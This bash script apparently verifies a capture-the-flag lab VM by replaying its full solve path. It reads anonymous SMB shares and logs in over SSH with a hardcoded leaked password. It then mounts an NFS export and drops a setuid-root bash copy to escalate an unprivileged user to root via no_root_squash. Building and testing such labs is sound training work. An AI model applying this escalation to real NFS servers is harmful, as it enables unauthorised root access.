#!/usr/bin/env bash
# verify.sh — proves all 10 flags are reachable, run from the host but
# exercising the guest's own loopback (via SSH) for every step, so any
# NAT/port quirks of this particular qemu test rig never matter -- what's
# tested is the same thing a real player would reach once this is
# exported and imported with real (bridged/host-only) networking.
#
# Flags 8-10 perform the REAL no_root_squash privesc: ctfbuilder (sudo
# on this guest) stands in for "the player's own attacking machine with
# root" -- mounts the NFS export over the loopback NFS protocol (not a
# local filesystem read), drops a setuid root shell on it, then an
# UNPRIVILEGED svc_crew SSH session (no sudo rights on this build)
# executes that shell to actually become root. This is the standard,
# real-world no_root_squash technique, not simulated.
set -euo pipefail
cd "$(dirname "$0")/.."

KEY="keys/ctfbuilder_ed25519"
PORT=2219
HOST="ctfbuilder@127.0.0.1"
SSH_OPTS=(-i "$KEY" -p "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null -o ConnectTimeout=10)
RELEASE_SECRET=$(cat ../organizer/release-secret.txt)
SVC_PASSWORD="Fathom-Crew2024!"

SSH() { ssh "${SSH_OPTS[@]}" "$HOST" "$@"; }

check() {
    local n="$1" got="$2"
    local want
    want=$(python3 -c "
import hmac, hashlib
d = hmac.new('$RELEASE_SECRET'.encode(), f'fathomline-intermediate-crewshare:$n'.encode(), hashlib.sha256).hexdigest()
print(f'HLC{{{d[:10]}}}')")
    if [ "$got" = "$want" ]; then
        echo "flag $n: OK ($got)"
    else
        echo "flag $n: MISMATCH got='$got' want='$want'" >&2
        exit 1
    fi
}

SSH "command -v sshpass >/dev/null 2>&1 || sudo apt-get install -y -qq sshpass >/dev/null 2>&1"

echo "== Flag 1-2: crew share (anonymous SMB) =="
F1=$(SSH "smbclient //127.0.0.1/crew -N -c 'get welcome.txt /tmp/w.txt' >/dev/null 2>&1; cat /tmp/w.txt" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 1 "$F1"
F2=$(SSH "smbclient //127.0.0.1/crew -N -c 'get crew_roster.txt /tmp/r.txt' >/dev/null 2>&1; cat /tmp/r.txt" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 2 "$F2"

echo "== Flag 3-4: ops share (unlisted, guest-accessible by name) =="
F3=$(SSH "smbclient //127.0.0.1/ops -N -c 'get readme.txt /tmp/or.txt' >/dev/null 2>&1; cat /tmp/or.txt" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 3 "$F3"
F4=$(SSH "smbclient //127.0.0.1/ops -N -c 'get maintenance_backup.cfg /tmp/mc.txt' >/dev/null 2>&1; cat /tmp/mc.txt" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 4 "$F4"

echo "== Flag 5-6: SSH foothold with the leaked credential =="
F5=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_crew@localhost cat user.txt")
check 5 "$F5"
F6=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_crew@localhost cat notes.txt" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 6 "$F6"

echo "== Flag 7: NFS export content, reached by actually mounting it over NFS =="
SSH "sudo mkdir -p /mnt/nfs-test && sudo mount -t nfs 127.0.0.1:/srv/nfs/engineering /mnt/nfs-test"
F7=$(SSH "cat /mnt/nfs-test/readme.txt" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 7 "$F7"

echo "== Flag 8-10: real no_root_squash privesc (setuid root shell dropped via the NFS mount, run by unprivileged svc_crew) =="
SSH "sudo cp /bin/bash /mnt/nfs-test/rootbash && sudo chmod 4755 /mnt/nfs-test/rootbash"
# Confirm it's genuinely root-owned+setuid on the server side, not squashed to nobody/nogroup.
OWNER=$(SSH "stat -c '%U:%a' /srv/nfs/engineering/rootbash")
if [ "$OWNER" != "root:4755" ]; then
    echo "no_root_squash check FAILED -- expected root:4755, got '$OWNER' (export may have squashed root)" >&2
    exit 1
fi
echo "no_root_squash confirmed: rootbash is $OWNER on the server, written by a mounting root client."

F8=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_crew@localhost '/srv/nfs/engineering/rootbash -p -c \"cat /var/log/crewshare_ops.log\"'" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 8 "$F8"
F9=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_crew@localhost '/srv/nfs/engineering/rootbash -p -c \"cat /root/decommission_notes.txt\"'" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 9 "$F9"
F10=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_crew@localhost '/srv/nfs/engineering/rootbash -p -c \"cat /root/root.txt\"'")
check 10 "$F10"

echo "== Confirming svc_crew genuinely has NO sudo rights (this tier's root path is NFS only) =="
if SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_crew@localhost 'sudo -n true'" 2>/dev/null; then
    echo "WARNING: svc_crew unexpectedly has sudo rights -- that would make this a GTFOBins box, not an NFS box." >&2
    exit 1
fi
echo "Confirmed: no sudo shortcut exists for svc_crew."

echo "== Cleanup =="
SSH "sudo rm -f /mnt/nfs-test/rootbash; sudo umount /mnt/nfs-test"

echo
echo "All 10 flags verified end-to-end, including the real no_root_squash escalation."
